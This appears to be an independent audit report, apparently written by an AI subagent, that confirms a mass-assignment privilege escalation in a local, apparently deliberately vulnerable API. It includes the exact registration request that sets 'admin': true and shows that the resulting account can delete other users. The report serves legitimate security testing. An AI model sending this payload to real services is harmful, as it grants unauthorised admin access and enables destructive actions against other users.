# H3 Audit — Mass assignment of `admin` on registration

**Hypothesis:** POST `/users/v1/register` accepts a client-supplied `admin` boolean and persists it, allowing privilege escalation at registration.  
**Class:** mass-assignment  
**Location:** POST `/users/v1/register`  
**Auditor:** independent subagent (no verifier evidence consulted)  
**Target:** http://localhost:5300  
**Verdict:** **audited-confirmed**

## Independent test design

Success criteria defined before running:

1. Register user A with body field `"admin": true` → registration succeeds.
2. Register user B with the same required fields only (no `admin`) → control.
3. Observe persisted `admin` flags (via `/users/v1/_debug`).
4. Confirm privilege impact: only the mass-assigned admin can call the admin-only `DELETE /users/v1/{username}`.

Disposable usernames with timestamp suffix `1785770880`.

## Reproduction

### 1. Register with client-supplied admin

```http
POST /users/v1/register
Content-Type: application/json

{
  "username": "audit_admin_1785770880",
  "password": "AuditPass9!",
  "email": "audit_admin_1785770880@audit.test",
  "admin": true
}
```

**Response:** HTTP 200  
`{"message": "Successfully registered. Login to receive an auth token.", "status": "success"}`

### 2. Control register (no admin field)

```http
POST /users/v1/register
Content-Type: application/json

{
  "username": "audit_ctrl_1785770880",
  "password": "AuditPass9!",
  "email": "audit_ctrl_1785770880@audit.test"
}
```

**Response:** HTTP 200 success (same message shape).

### 3. Persistence check via debug listing

`GET /users/v1/_debug` returned (filtered to this audit’s users):

```json
{
  "admin": true,
  "email": "audit_admin_1785770880@audit.test",
  "password": "AuditPass9!",
  "username": "audit_admin_1785770880"
}
{
  "admin": false,
  "email": "audit_ctrl_1785770880@audit.test",
  "password": "AuditPass9!",
  "username": "audit_ctrl_1785770880"
}
```

The client-supplied `admin: true` was stored; the control without that field remained non-admin.

### 4. Privilege escalation impact

Registered a third disposable user `audit_victim_1785770880` as delete target.

- Logged in as **control** (`audit_ctrl_1785770880`), then:
  - `DELETE /users/v1/audit_victim_1785770880` with control Bearer token  
  - **HTTP 401** `{"status":"fail","message":"Only Admins may delete users!"}`
- Logged in as **mass-assigned admin** (`audit_admin_1785770880`), then:
  - `DELETE /users/v1/audit_victim_1785770880` with that Bearer token  
  - **HTTP 200** `{"message":"User deleted.","status":"success"}`

So the persisted `admin` flag is not cosmetic: it unlocks admin-only operations.

## Notes

- OpenAPI documents only `username` / `password` / `email` for register; `admin` is undocumented but accepted and applied when the app is in vulnerable mode.
- JSON Schema for register does not declare `admin`, but also does not set `additionalProperties: false`, so the extra field is not rejected by schema validation.
- Source review (independent, after live proof) matches: in `api_views/users.py` `register_user()`, when `vuln` is set and `'admin' in request_data`, the boolean is copied onto the new `User` row.

## Conclusion

Independently reproduced: a client can set `admin` at registration; the value is persisted and grants real admin privileges (user deletion). Finding **confirmed**.
